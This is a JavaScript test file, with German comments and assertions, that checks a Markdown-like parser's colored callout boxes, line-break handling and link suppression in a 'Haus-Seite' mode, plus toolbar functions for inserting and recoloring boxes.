// ===== 17. Die Haus-Seite: Kasten, Zeilen, keine Links (3400da, 0.1.28 „box") =====

{
  const HAUS = { boxes: true, keepBreaks: true, links: false };
  const b = parseText("> [rot] **Achtung:** heute zu\n> morgen wieder auf", HAUS)[0];
  ok(b.kind === "box" && b.tone === "rot", "> [rot] wird ein roter Kasten");
  ok(b.kind === "box" && shape(b.paragraphs[0]).startsWith("bold"), "fett im Kasten bleibt fett");
  ok(b.kind === "box" && b.paragraphs[0].some((n) => n.kind === "break"), "im Kasten bleibt eine Zeile eine Zeile");
  ok(parseText("> ohne Marke", HAUS)[0].tone === "gelb", "Kasten ohne Marke ist gelb");
  ok(parseText("> [lila] x", HAUS)[0].tone === "gelb", "unbekannte Farbe ist gelb");
  ok(inlineTextOf(parseText("> [lila] x", HAUS)[0]) === "x", "die Farb-Marke steht nicht im Text");
  ok(parseText("> [rot] x")[0].kind === "quote", "ohne `boxes` bleibt > ein Zitat (die App)");
  const box = parseText("> [grau] [Link](https://x.de) und `code`", HAUS)[0];
  ok(!JSON.stringify(box).includes('"link"') && !JSON.stringify(box).includes('"code"'), "im Kasten nur fett und kursiv");
  const zeilen = parseText("Lärchenweg 2\n51570 Windeck", HAUS)[0];
  ok(zeilen.children.some((n) => n.kind === "break"), "Haus-Seite: eine Zeile bleibt eine Zeile");
  ok(!parseText("Lärchenweg 2\n51570 Windeck")[0].children.some((n) => n.kind === "break"), "App: einfacher Umbruch bleibt Leerzeichen");
  ok(!findLink(parseText("[Seite](https://x.de)", HAUS)[0].children), "Haus-Seite: Links bleiben Text");
  ok(plainText("[Seite](https://x.de)") === "Seite", "App: Links bleiben Links");
  ok(parseText("- a\n- b", HAUS)[0].kind === "list", "eine Zeile mit „- “ wird eine Liste");

  // Die Leiste: Kasten setzen, finden, umfärben.
  const r = applyFormat("Achtung\nzweite", 0, 14, "callout");
  ok(r.text === "> [gelb] Achtung\n> zweite", "Hinweis-Kasten: gelb vor die erste Zeile, > vor die übrigen");
  ok(parseText(r.text, HAUS)[0].kind === "box", "Rundlauf: was die Leiste schreibt, liest der Zerleger als Kasten");
  const t = "Vorher\n\n> [gelb] eins\n> zwei\n\nNachher";
  ok(boxAt(t, t.indexOf("zwei"))?.tone === "gelb", "der Cursor in der zweiten Kasten-Zeile findet den Kasten");
  ok(boxAt(t, t.indexOf("Nachher")) === null && boxAt(t, 2) === null, "außerhalb kein Kasten");
  const g = setBoxTone(t, t.indexOf("zwei"), "haus");
  ok(g?.text === "Vorher\n\n> [haus] eins\n> zwei\n\nNachher", "umfärben schreibt nur die Marke um");
  const ohne = setBoxTone("> eins", 3, "rot");
  ok(ohne?.text === "> [rot] eins", "ein Kasten ohne Marke bekommt eine");
}

console.log(`${pass} ok, ${fail} fail`);
process.exit(fail ? 1 : 0);
